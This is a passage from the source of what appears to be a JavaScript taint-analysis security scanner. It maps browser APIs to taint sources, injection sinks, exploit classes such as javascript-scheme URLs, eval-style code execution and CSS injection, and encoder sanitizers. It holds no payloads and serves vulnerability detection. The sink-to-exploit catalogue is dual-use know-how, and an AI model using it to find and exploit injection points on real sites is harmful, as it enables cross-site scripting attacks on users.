        getElementsByTagName:   { returnType: 'HTMLCollection' },
        getElementsByTagNameNS: { returnType: 'HTMLCollection' },
        getElementsByClassName: { returnType: 'HTMLCollection' },
        closest:           { returnType: 'HTMLElement', nullable: true },
        matches:           { args: [{}], returnType: 'Boolean' },
        hasAttribute:      { args: [{}], returnType: 'Boolean' },
        hasAttributeNS:    { args: [{}, {}], returnType: 'Boolean' },
        hasAttributes:     { returnType: 'Boolean' },
        getAttributeNames: { returnType: 'Array', innerType: 'String' },
        getAttributeNode:    { args: [{}], returnType: 'Attr', nullable: true },
        getAttributeNodeNS:  { args: [{}, {}], returnType: 'Attr', nullable: true },
        setAttributeNode:    { args: [{}], returnType: 'Attr', nullable: true },
        setAttributeNodeNS:  { args: [{}], returnType: 'Attr', nullable: true },
        removeAttributeNode: { args: [{}], returnType: 'Attr' },
        toggleAttribute:     { args: [{}, {}], returnType: 'Boolean' },
        remove:            {},
        getBoundingClientRect: {},
      },
    },
    // Element.dataset's map. It declares no properties: every
    // key is user-chosen, so reads resolve through the element's
    // DOM cell (a value analyzed code wrote) or fall back to the
    // opaque `dom-state` read.
    DOMStringMap: { selfSource: null },
    HTMLElement: { extends: 'Element' },
    HTMLIFrameElement: {
      extends: 'HTMLElement',
      props: {
        src:             { sink: 'url',  exploit: 'url-javascript-scheme' },
        srcdoc:          { sink: 'html', exploit: 'html-document-write'   },
        contentWindow:   { readType: 'Window' },
        contentDocument: { readType: 'Document' },
      },
    },
    HTMLScriptElement: {
      extends: 'HTMLElement',
      props: {
        src:          { sink: 'url',  exploit: 'url-script' },
        href:         { sink: 'url',  exploit: 'url-script' },
        'xlink:href': { sink: 'url',  exploit: 'url-script' },
        textContent:  { sink: 'code', exploit: 'js-expression' },
        text:         { sink: 'code', exploit: 'js-expression' },
        innerText:    { sink: 'code', exploit: 'js-expression' },
      },
      methods: {
        appendChild:     { args: [{ sink: 'code', exploit: 'js-expression' }], returnType: 'Node' },
        insertBefore:    { args: [{ sink: 'code', exploit: 'js-expression' }, {}], returnType: 'Node' },
        replaceChild:    { args: [{ sink: 'code', exploit: 'js-expression' }, {}], returnType: 'Node' },
        append:          { args: [{ sink: 'code', exploit: 'js-expression' }], restSink: { sink: 'code', exploit: 'js-expression' } },
        prepend:         { args: [{ sink: 'code', exploit: 'js-expression' }], restSink: { sink: 'code', exploit: 'js-expression' } },
        replaceChildren: { args: [{ sink: 'code', exploit: 'js-expression' }], restSink: { sink: 'code', exploit: 'js-expression' } },
        insertAdjacentText: { args: [{}, { sink: 'code', exploit: 'js-expression' }] },
      },
    },
    HTMLEmbedElement: {
      extends: 'HTMLElement',
      props: { src: { sink: 'url', exploit: 'url-script' } },
    },
    HTMLObjectElement: {
      extends: 'HTMLElement',
      props: {
        data:            { sink: 'url', exploit: 'url-script' },
        contentWindow:   { readType: 'Window' },
        contentDocument: { readType: 'Document' },
      },
    },
    HTMLFrameElement: {
      extends: 'HTMLElement',
      props: {
        src:             { sink: 'url', exploit: 'url-javascript-scheme' },
        contentWindow:   { readType: 'Window' },
        contentDocument: { readType: 'Document' },
      },
    },
    HTMLAnchorElement: {
      extends: 'HTMLElement',
      props: {
        href:     { sink: 'url', exploit: 'url-javascript-scheme', readType: 'String' },
        protocol: { sink: 'navigation', exploit: 'url-javascript-scheme', readType: 'String' },
        origin:   { readType: 'String' },
        host:     { readType: 'String' },
        hostname: { readType: 'String' },
        port:     { readType: 'String' },
        pathname: { readType: 'String' },
        search:   { readType: 'String' },
        hash:     { readType: 'String' },
        username: { readType: 'String' },
        password: { readType: 'String' },
      },
    },
    HTMLAreaElement: {
      extends: 'HTMLElement',
      props: {
        href:     { sink: 'url', exploit: 'url-javascript-scheme', readType: 'String' },
        protocol: { sink: 'navigation', exploit: 'url-javascript-scheme', readType: 'String' },
        origin:   { readType: 'String' },
        host:     { readType: 'String' },
        hostname: { readType: 'String' },
        port:     { readType: 'String' },
        pathname: { readType: 'String' },
        search:   { readType: 'String' },
        hash:     { readType: 'String' },
        username: { readType: 'String' },
        password: { readType: 'String' },
      },
    },
    HTMLBaseElement: {
      extends: 'HTMLElement',
      props: { href: { sink: 'url', exploit: 'url-script' } },
    },
    HTMLLinkElement: {
      extends: 'HTMLElement',
      props: { href: { sink: 'url', exploit: 'url-script' } },
    },
    HTMLMetaElement: {
      extends: 'HTMLElement',
      props: { content: { sink: 'url', severity: 'medium', exploit: 'meta-refresh' } },
    },
    HTMLFormElement: {
      extends: 'HTMLElement',
      props: { action: { sink: 'url', exploit: 'url-javascript-scheme' } },
    },
    HTMLInputElement: {
      extends: 'HTMLElement',
      props: {
        formAction: { sink: 'url', severity: 'medium', exploit: 'url-javascript-scheme' },
        files:      { readType: 'FileList' },
      },
    },
    HTMLButtonElement: {
      extends: 'HTMLElement',
      props: { formAction: { sink: 'url', severity: 'medium', exploit: 'url-javascript-scheme' } },
    },
    HTMLStyleElement: {
      extends: 'HTMLElement',
      props: {
        textContent: { sink: 'css', exploit: 'css-injection' },
        innerText:   { sink: 'css', exploit: 'css-injection' },
      },
      methods: {
        appendChild:     { args: [{ sink: 'css', exploit: 'css-injection' }], returnType: 'Node' },
        insertBefore:    { args: [{ sink: 'css', exploit: 'css-injection' }, {}], returnType: 'Node' },
        replaceChild:    { args: [{ sink: 'css', exploit: 'css-injection' }, {}], returnType: 'Node' },
        append:          { args: [{ sink: 'css', exploit: 'css-injection' }], restSink: { sink: 'css', exploit: 'css-injection' } },
        prepend:         { args: [{ sink: 'css', exploit: 'css-injection' }], restSink: { sink: 'css', exploit: 'css-injection' } },
        replaceChildren: { args: [{ sink: 'css', exploit: 'css-injection' }], restSink: { sink: 'css', exploit: 'css-injection' } },
      },
    },
    HTMLImageElement:  { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLVideoElement:  { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLAudioElement:  { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLSourceElement: { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLTrackElement:  { extends: 'HTMLElement', props: { src: { readType: 'String' } } },
    HTMLTemplateElement: { extends: 'HTMLElement', props: { content: { readType: 'DocumentFragment' } } },
    HTMLCanvasElement: {
      extends: 'HTMLElement',
      props: { width: { readType: 'Number' }, height: { readType: 'Number' } },
      methods: { getContext: {}, toDataURL: { returnType: 'String' }, toBlob: {} },
    },
    HTMLCollection: {
      // Element-typed iterable: `.forEach(el => ...)` binds
      // `el` as an HTMLElement (see typed-iterable handler
      // in applyMethod).
      iteratesType: 'HTMLElement',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item:         { returnType: 'HTMLElement' },
        namedItem:    { returnType: 'HTMLElement' },
      },
    },
    NodeList: {
      iteratesType: 'HTMLElement',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item:    { returnType: 'HTMLElement' },
        forEach: { args: [{ usesReceiverIteratesType: true }], callbackArgs: [0] },
        entries: {},
        keys:    {},
        values:  {},
      },
    },

    // --- Network types ---
    Response: {
      props: {
        ok:         { readType: 'Boolean' },
        status:     { readType: 'Number' },
        statusText: { readType: 'String' },
        url:        { source: 'url', readType: 'String' },
        headers:    { readType: 'Headers' },
        body:       { source: 'network', readType: 'ReadableStream' },
        bodyUsed:   { readType: 'Boolean' },
        redirected: { readType: 'Boolean' },
        type:       { readType: 'String' },
      },
      methods: {
        // Each body-reader method returns Promise<T> — the
        // walker reads `innerType` when it sees a `.then(cb)`
        // or `await` on the result chain so `cb` / the awaited
        // value is typed correctly.
        json:        { source: 'network', delivery: 'network-response', returnType: 'Promise', innerType: 'Object', jsonDecoded: true },
        text:        { source: 'network', delivery: 'network-response', returnType: 'Promise', innerType: 'String' },
        blob:        { source: 'network', returnType: 'Promise', innerType: 'Blob' },
        arrayBuffer: { source: 'network', returnType: 'Promise', innerType: 'ArrayBuffer' },
        formData:    { source: 'network', returnType: 'Promise', innerType: 'FormData' },
        bytes:       { source: 'network', returnType: 'Promise', innerType: 'Uint8Array' },
        clone:       { returnType: 'Response' },
      },
    },
    // Promise<T>: `innerType` on the chain binding records T.
    // `.then(cb)` dispatches the callback with a typed first
    // arg whose typeName is the innerType. `.catch/finally`
    // don't expose the resolved value's type the same way.
    Promise: {
      methods: {
        // `.then(onFulfilled, onRejected)` — BOTH arguments are
        // callbacks the runtime invokes, so the engine has to
        // walk them or every `fetch(u).then(r => …)` body goes
        // unanalysed. `callbackResolvesReceiver` additionally
        // says the first parameter receives the promise's
        // resolution value, which is how taint reaches the
        // handler at all.
        then:    {
          returnType: 'Promise',
          args: [{ usesReceiverInnerType: true }, {}],
          callbackArgs: [0, 1],
          callbackResolvesReceiver: true,
          callbackRejectArg: 1,
        },
        catch:   { returnType: 'Promise', args: [{}], callbackArgs: [0], callbackRejectArg: 0 },
        finally: { returnType: 'Promise', args: [{}], callbackArgs: [0] },
      },
    },
    // Standard ECMAScript built-in prototype & object types.
    Object: {
      methods: {
        toString:             { returnType: 'String' },
        toLocaleString:       { returnType: 'String' },
        valueOf:              { returnType: 'Object' },
        hasOwnProperty:       { args: [{}], returnType: 'Boolean' },
        isPrototypeOf:        { args: [{}], returnType: 'Boolean' },
        propertyIsEnumerable: { args: [{}], returnType: 'Boolean' },
        __defineGetter__:     { args: [{}, {}], returnType: 'Undefined' },
        __defineSetter__:     { args: [{}, {}], returnType: 'Undefined' },
        __lookupGetter__:     { args: [{}], returnType: 'Function' },
        __lookupSetter__:     { args: [{}], returnType: 'Function' },
      },
    },
    Function: {
      extends: 'Object',
      methods: {
        call:     {},
        apply:    {},
        bind:     { returnType: 'Function' },
        toString: { returnType: 'String' },
      },
    },
    Array: {
      extends: 'Object',
      props: { length: { readType: 'Number' } },
      methods: {
        slice:       { returnType: 'Array', preservesLabelsFromReceiver: true },
        push:        { returnType: 'Number', mutatesThis: true },
        pop:         { mutatesThis: true, preservesLabelsFromReceiver: true },
        shift:       { mutatesThis: true, preservesLabelsFromReceiver: true },
        unshift:     { returnType: 'Number', mutatesThis: true },
        concat:      { returnType: 'Array', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true },
        indexOf:     { returnType: 'Number' },
        lastIndexOf: { returnType: 'Number' },
        splice:      { returnType: 'Array', mutatesThis: true, preservesLabelsFromReceiver: true },
        join:        { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true },
        map:         { returnType: 'Array' },
        filter:      { returnType: 'Array' },
        forEach:     {},
        reduce:      {},
        reduceRight: {},
        flat:        { returnType: 'Array', preservesLabelsFromReceiver: true },
        flatMap:     { returnType: 'Array' },
        includes:    { returnType: 'Boolean' },
        some:        { returnType: 'Boolean' },
        every:       { returnType: 'Boolean' },
        find:        {},
        findIndex:   { returnType: 'Number' },
        findLast:    {},
        findLastIndex: { returnType: 'Number' },
        reverse:     { returnType: 'Array', mutatesThis: true, preservesLabelsFromReceiver: true },
        sort:        { returnType: 'Array', mutatesThis: true, preservesLabelsFromReceiver: true },
        toReversed:  { returnType: 'Array', preservesLabelsFromReceiver: true },
        toSorted:    { returnType: 'Array', preservesLabelsFromReceiver: true },
        toSpliced:   { returnType: 'Array', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true },
        with:        { returnType: 'Array', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true },
        at:          { preservesLabelsFromReceiver: true },
        fill:        { returnType: 'Array', mutatesThis: true, preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true },
        copyWithin:  { returnType: 'Array', mutatesThis: true, preservesLabelsFromReceiver: true },
        entries:     {},
        keys:        {},
        values:      {},
      },
    },
    RegExp: {
      extends: 'Object',
      props: {
        source:      { readType: 'String' },
        flags:       { readType: 'String' },
        global:      { readType: 'Boolean' },
        ignoreCase:  { readType: 'Boolean' },
        multiline:   { readType: 'Boolean' },
        dotAll:      { readType: 'Boolean' },
        unicode:     { readType: 'Boolean' },
        unicodeSets: { readType: 'Boolean' },
        sticky:      { readType: 'Boolean' },
        hasIndices:  { readType: 'Boolean' },
        lastIndex:   { readType: 'Number' },
      },
      methods: {
        test:     { args: [{}], returnType: 'Boolean' },
        exec:     { args: [{}], preservesLabelsFromArg: 0, facts: 'substring' },
        toString: { returnType: 'String' },
      },
    },
    Date:    { extends: 'Object' },
    Error:   { extends: 'Object', props: { message: { readType: 'String' }, name: { readType: 'String' }, stack: { readType: 'String' } } },
    Map:     { extends: 'Object', props: { size: { readType: 'Number' } } },
    Set:     { extends: 'Object', props: { size: { readType: 'Number' } } },
    WeakMap: { extends: 'Object' },
    WeakSet: { extends: 'Object' },
    WeakRef: { extends: 'Object' },
    ArrayBuffer: { extends: 'Object' },
    DataView:    { extends: 'Object' },
    Boolean: {
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        valueOf:  { returnType: 'Boolean', preservesLabelsFromReceiver: true, facts: 'identity' },
      },
    },
    Number: {
      methods: {
        toString:      { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        toFixed:       { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        toExponential: { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        toPrecision:   { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        valueOf:       { returnType: 'Number', preservesLabelsFromReceiver: true, facts: 'identity' },
      },
    },
    Symbol:  {},
    BigInt: {
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        valueOf:  { returnType: 'BigInt', preservesLabelsFromReceiver: true, facts: 'identity' },
      },
    },
    XMLHttpRequest: {
      extends: 'EventTarget',
      props: {
        responseText:     { source: 'network', readType: 'String' },
        response:         { source: 'network' },
        responseXML:      { source: 'network' },
        status:           { readType: 'Number' },
        statusText:       { readType: 'String' },
        withCredentials:  { readType: 'Boolean' },
        readyState:       { readType: 'Number' },
        responseType:     { readType: 'String' },
        responseURL:      { source: 'url', readType: 'String' },
        timeout:          { readType: 'Number' },
        upload:           { readType: 'EventTarget' },
        onload:           {},
        onerror:          {},
        onabort:          {},
        ontimeout:        {},
        onreadystatechange: {},
      },
      methods: {
        open: {
          args: [{}, {}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', urlArg: 1, methodArg: 0 },
        },
        send: {
          args: [{}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', xhrOp: 'send' },
        },
        setRequestHeader: {
          args: [{}, {}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', xhrOp: 'setRequestHeader' },
        },
        getResponseHeader:     { args: [{}], returnType: 'String', nullable: true },
        getAllResponseHeaders: { returnType: 'String' },
        overrideMimeType:      { args: [{}] },
        abort:                 {},
      },
    },
    WebSocket: {
      extends: 'EventTarget',
      methods: {
        send:  { args: [{}] },
        close: {},
      },
    },
    EventSource: {
      extends: 'EventTarget',
      methods: {
        close: {},
      },
    },
    WebTransport: {
      extends: 'Object',
      props: {
        ready:                        { readType: 'Promise' },
        closed:                       { readType: 'Promise' },
        incomingBidirectionalStreams: { readType: 'ReadableStream' },
        incomingUnidirectionalStreams:{ readType: 'ReadableStream' },
        datagrams:                    { readType: 'Object' },
      },
      methods: {
        close:                     {},
        createBidirectionalStream: { returnType: 'Promise' },
        createUnidirectionalStream:{ returnType: 'Promise' },
      },
    },

    // --- String (for label-preserving string methods) ---
    //
    // `smtOp` names a string-theory operation understood by
    // `applySmtCallOp` in src/transfer.js. When the receiver has
    // a formula and the arg formulas are available, the call's
    // return value is given a derived SMT formula so downstream
    // path-condition composition and PoC synthesis can solve for
    // a concrete attacker input. Descriptors WITHOUT `smtOp` fall
    // back to the opaque-with-labels behaviour and, if a taint
    // flow reaches a sink without a valueFormula, raise an
    // `unsolvable-math` assumption naming the unmodelled op.
    // `facts` declares which sanitizer / guard facts of the receiver
    // still hold for the result (src/taint-facts.js `propagate`):
    //   'identity'  same string (`toString`, `repeat(1)`)
    //   'case'      ASCII case mapping (drops non-ASCII-decided URL states)
    //   'trim'      strips Unicode whitespace (drops non-ASCII-decided URL states)
    //   'repeat'    0 or >= 2 copies (drops positional HTML/URL states)
    //   'substring' any contiguous part of the receiver
    // A method without `facts` DROPS them — `replace`, `concat`, the
    // `pad*` methods get precise handling in the string builtins;
    // `normalize` can compose `<` out of compatibility characters.
    String: {
      methods: {
        slice:       { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'slice', facts: 'substring' },
        substring:   { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'substring', facts: 'substring' },
        substr:      { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'substr', facts: 'substring' },
        toLowerCase: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsToLowerCase', facts: 'case' },
        toUpperCase: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsToUpperCase', facts: 'case' },
        trim:        { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrim', facts: 'trim' },
        trimStart:   { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrimStart', facts: 'trim' },
        trimLeft:    { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrimStart', facts: 'trim' },
        trimEnd:     { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrimEnd', facts: 'trim' },
        trimRight:   { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrimEnd', facts: 'trim' },
        charAt:      { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'charAt', facts: 'substring' },
        at:          { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'at', facts: 'substring' },
        concat:      { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'concat'      },
        repeat:      { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'unmodelled:repeat', facts: 'repeat' },
        replace:     { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'replace'     },
        replaceAll:  { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'replaceAll'  },
        padStart:    { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'unmodelled:padStart' },
        padEnd:      { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'unmodelled:padEnd'   },
        normalize:   { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'unmodelled:normalize' },
        split:       { preservesLabelsFromReceiver: true, smtOp: 'unmodelled:split', facts: 'substring' },
        indexOf:     { returnType: 'Number', smtOp: 'indexOf'   },
        lastIndexOf: { returnType: 'Number', smtOp: 'lastIndexOf' },
        includes:    { returnType: 'Boolean', smtOp: 'includes'   },
        startsWith:  { returnType: 'Boolean', smtOp: 'startsWith' },
        endsWith:    { returnType: 'Boolean', smtOp: 'endsWith'   },
        toString:    { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'identity', facts: 'identity' },
      },
      props: {
        length: { smtOp: 'length' },
      },
    },

    // --- Global callables ---
    GlobalEval: {
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        effect: { kind: 'code-eval', form: 'eval', codeArg: 0 },
      },
    },
    GlobalFunctionCtor: {
      builtinName: 'Function',
      construct: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
        returnType: 'Function',
      },
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
        returnType: 'Function',
      },
    },
    GlobalAsyncFunctionCtor: {
      builtinName: 'AsyncFunction',
      construct: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
        returnType: 'Function',
      },
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
        returnType: 'Function',
      },
    },
    GlobalGeneratorFunctionCtor: {
      builtinName: 'GeneratorFunction',
      construct: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
        returnType: 'Function',
      },
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
        returnType: 'Function',
      },
    },
    GlobalAsyncGeneratorFunctionCtor: {
      builtinName: 'AsyncGeneratorFunction',
      construct: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
        returnType: 'Function',
      },
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
        returnType: 'Function',
      },
    },
    GlobalSetTimeout: {
      // Arg 0 is either a code-string (sink: 'code') or a
      // callback function. callbackArgs: [0] tells the engine
      // to walk the callback when it's a function value.
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }, {}],
        callbackArgs: [0],
        callbackExtraArgsFrom: 2,
        effect: { kind: 'code-eval', form: 'timer', timerName: 'setTimeout', codeArg: 0 },
      },
    },
    GlobalSetInterval: {
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }, {}],
        callbackArgs: [0],
        callbackExtraArgsFrom: 2,
        effect: { kind: 'code-eval', form: 'timer', timerName: 'setInterval', codeArg: 0 },
      },
    },
    GlobalFetch: {
      // `fetch(...)` returns Promise<Response>. The walker
      // attaches `innerType: 'Response'` to the result chain
      // so `.then(r => r.json())` types `r` as Response. The
      // `source: 'network'` label is applied to the Promise
      // itself (matches the legacy TAINT_SOURCE_CALLS
      // behaviour that treats the call result as attacker-
      // influenced data).
      call: {
        source: 'network',
        returnType: 'Promise',
        innerType: 'Response',
        effect: { kind: 'network-request', transport: 'fetch', urlArg: 0, initArg: 1 },
      },
    },
    GlobalXMLHttpRequestCtor: {
      construct: { source: 'network', returnType: 'XMLHttpRequest' },
    },
    // Constructor singletons for common instance types. These
    // let `new FileReader()` / `new WebSocket(url)` / etc.
    // resolve to their instance type at binding-tag time.
    GlobalFileReaderCtor: {
      construct: { returnType: 'FileReader' },
    },
    GlobalWebSocketCtor: {
      construct: {
        source: 'network',
        returnType: 'WebSocket',
        effect: { kind: 'network-request', transport: 'WebSocket', urlArg: 0 },
      },
    },
    GlobalEventSourceCtor: {
      construct: {
        source: 'network',
        returnType: 'EventSource',
        effect: { kind: 'network-request', transport: 'EventSource', urlArg: 0 },
      },
    },
    GlobalWebTransportCtor: {
      builtinName: 'WebTransport',
      construct: {
        source: 'network',
        returnType: 'WebTransport',
        effect: { kind: 'network-request', transport: 'WebTransport', urlArg: 0 },
      },
    },
    GlobalURLCtor: {
      builtinName: 'URL',
      construct: { returnType: 'URL' },
      methods: {
        createObjectURL: { args: [{}], returnType: 'String', preservesLabelsFromArg: 0 },
        revokeObjectURL: { args: [{}] },
        parse:           { args: [{}, {}], returnType: 'URL' },
        canParse:        { args: [{}, {}], returnType: 'Boolean' },
      },
    },
    GlobalBlobCtor: {
      construct: { returnType: 'Blob', preservesLabelsFromArg: 0 },
    },
    GlobalFileCtor: {
      construct: { returnType: 'File', preservesLabelsFromArg: 0 },
    },
    GlobalImportScripts: {
      call: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        restSink: { sink: 'url', severity: 'high', exploit: 'url-script' },
        effect: { kind: 'resource-load', resourceType: 'script', allArgs: true },
      },
    },
    GlobalImport: {
      call: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        returnType: 'Promise',
        effect: { kind: 'resource-load', resourceType: 'script', urlArg: 0 },
      },
    },
    GlobalURLSearchParamsCtor: {
      construct: { returnType: 'URLSearchParams' },
    },
    // URL instances — props carry the `url` label because
    // constructing a URL from any string doesn't sanitize it.
    URL: {
      props: {
        href:     { source: 'url', readType: 'String' },
        hash:     { source: 'url', readType: 'String' },
        search:   { source: 'url', readType: 'String' },
        pathname: { source: 'url', readType: 'String' },
        host:     { source: 'url', readType: 'String' },
        hostname: { source: 'url', readType: 'String' },
        origin:   { source: 'url', readType: 'String' },
        port:     { source: 'url', readType: 'String' },
        protocol: { source: 'url', readType: 'String' },
        searchParams: { readType: 'URLSearchParams', delivery: 'location-search' },
      },
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        toJSON:   { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
      },
    },
    // URLSearchParams: iterating / reading query-string
    // values produces url-labelled strings.
    URLSearchParams: {
      props: {
        size: { readType: 'Number' },
      },
      methods: {
        get:      { source: 'url', returnType: 'String', nullable: true, delivery: 'location-search' },
        getAll:   { source: 'url', delivery: 'location-search' },
        keys:     {},
        values:   { source: 'url', delivery: 'location-search' },
        entries:  { source: 'url', delivery: 'location-search' },
        has:      {},
        set:      {},
        append:   {},
        delete:   {},
        forEach:  { args: [{}], callbackArgs: [0] },
        toString: { source: 'url', returnType: 'String', delivery: 'location-search' },
      },
    },
    // Blob / File: opaque file content.
    Blob: {
      methods: {
        text:        { source: 'file', returnType: 'Promise', innerType: 'String' },
        arrayBuffer: { source: 'file', returnType: 'Promise', innerType: 'ArrayBuffer' },
        bytes:       { source: 'file', returnType: 'Promise', innerType: 'Uint8Array' },
        stream:      { source: 'file', returnType: 'ReadableStream' },
        slice:       { returnType: 'Blob', preservesLabelsFromReceiver: true },
      },
    },
    File: {
      extends: 'Blob',
      props: {
        name:         { source: 'file', readType: 'String' },
        lastModified: {},
      },
    },
    FileList: {
      iteratesType: 'File',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item: { returnType: 'File' },
      },
    },
    // FormData: form submission payload.
    FormData: {
      methods: {
        get:    { source: 'postMessage', returnType: 'String', nullable: true },
        getAll: { source: 'postMessage' },
        has:    {},
        keys:   {},
        values: { source: 'postMessage' },
        entries:{ source: 'postMessage' },
        forEach:{ args: [{}], callbackArgs: [0] },
        append: {}, set: {}, delete: {},
      },
    },
    GlobalFormDataCtor: {
      construct: { returnType: 'FormData' },
    },
    // Headers: HTTP header access. Response headers carry
    // server-controlled data so they're network-labelled.
    Headers: {
      methods: {
        get:    { source: 'network', returnType: 'String', nullable: true },
        has:    {},
        keys:   {},
        values: { source: 'network' },
        entries:{ source: 'network' },
        forEach:{ args: [{}], callbackArgs: [0] },
        append: {}, set: {}, delete: {},
      },
    },
    GlobalHeadersCtor: {
      construct: { returnType: 'Headers' },
    },
    // BroadcastChannel: cross-tab messaging, equivalent to
    // window.postMessage from a security standpoint.
    BroadcastChannel: {
      extends: 'EventTarget',
      props: {
        name: { readType: 'String' },
      },
      methods: {
        postMessage: { args: [{}] },
        close: {},
      },
    },
    GlobalBroadcastChannelCtor: {
      construct: { returnType: 'BroadcastChannel' },
    },
    // MessagePort: postMessage channel.
    MessagePort: {
      extends: 'EventTarget',
      methods: {
        postMessage: { args: [{}] },
        start: {}, close: {},
      },
    },
    // Worker / SharedWorker / ServiceWorker: postMessage channels.
    Worker: {
      extends: 'EventTarget',
      methods: {
        postMessage: { args: [{}] },
        terminate: {},
      },
    },
    GlobalWorkerCtor: {
      construct: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        returnType: 'Worker',
        effect: { kind: 'resource-load', resourceType: 'worker', urlArg: 0 },
      },
    },
    IDBObjectStore: {
      methods: {
        get: { source: 'storage' },
        put: {},
        add: {},
        delete: {},
      },
    },
    Cache: {
      methods: {
        match:    { source: 'storage', returnType: 'Promise', innerType: 'Response' },
        matchAll: { source: 'storage', returnType: 'Promise', innerType: 'Array' },
        add:      { returnType: 'Promise' },
        addAll:   { returnType: 'Promise' },
        put:      { returnType: 'Promise' },
        delete:   { returnType: 'Promise', innerType: 'Boolean' },
        keys:     { returnType: 'Promise', innerType: 'Array' },
      },
    },
    CacheStorage: {
      methods: {
        match:  { source: 'storage', returnType: 'Promise', innerType: 'Response' },
        open:   { returnType: 'Promise', innerType: 'Cache' },
        has:    { returnType: 'Promise', innerType: 'Boolean' },
        delete: { returnType: 'Promise', innerType: 'Boolean' },
        keys:   { returnType: 'Promise', innerType: 'Array' },
      },
    },
    // Decoders propagate labels from argument 0 without falsely
    // tainting pure string literals like `atob("aGVsbG8=")`.
    GlobalDecodeURIComponent: {
      call: { returnType: 'String', preservesLabelsFromArg: 0 },
    },
    GlobalDecodeURI: {
      call: { returnType: 'String', preservesLabelsFromArg: 0 },
    },
    GlobalAtob: {
      call: { returnType: 'String', preservesLabelsFromArg: 0 },
    },
    // Context-scoped sanitizers: `sanitizer: true` marks known
    // sanitizers, and `sanitizes` lists the FACTS their output carries.
    // An entry starting with '@' names a fact bundle of
    // src/taint-facts.js — the encoder's exact output alphabet (or
    // `@number` for numeric/boolean casts, which are inert everywhere
    // EXCEPT URL host/origin position where decimal IPv4 addresses can
    // select an attacker origin, or immediately after `<` in tagopen).
    GlobalEncodeURIComponent: { call: { returnType: 'String', sanitizer: true, sanitizes: ['@encodeURIComponent'] } },
    GlobalEncodeURI:          { call: { returnType: 'String', sanitizer: true, sanitizes: ['@encodeURI'] } },
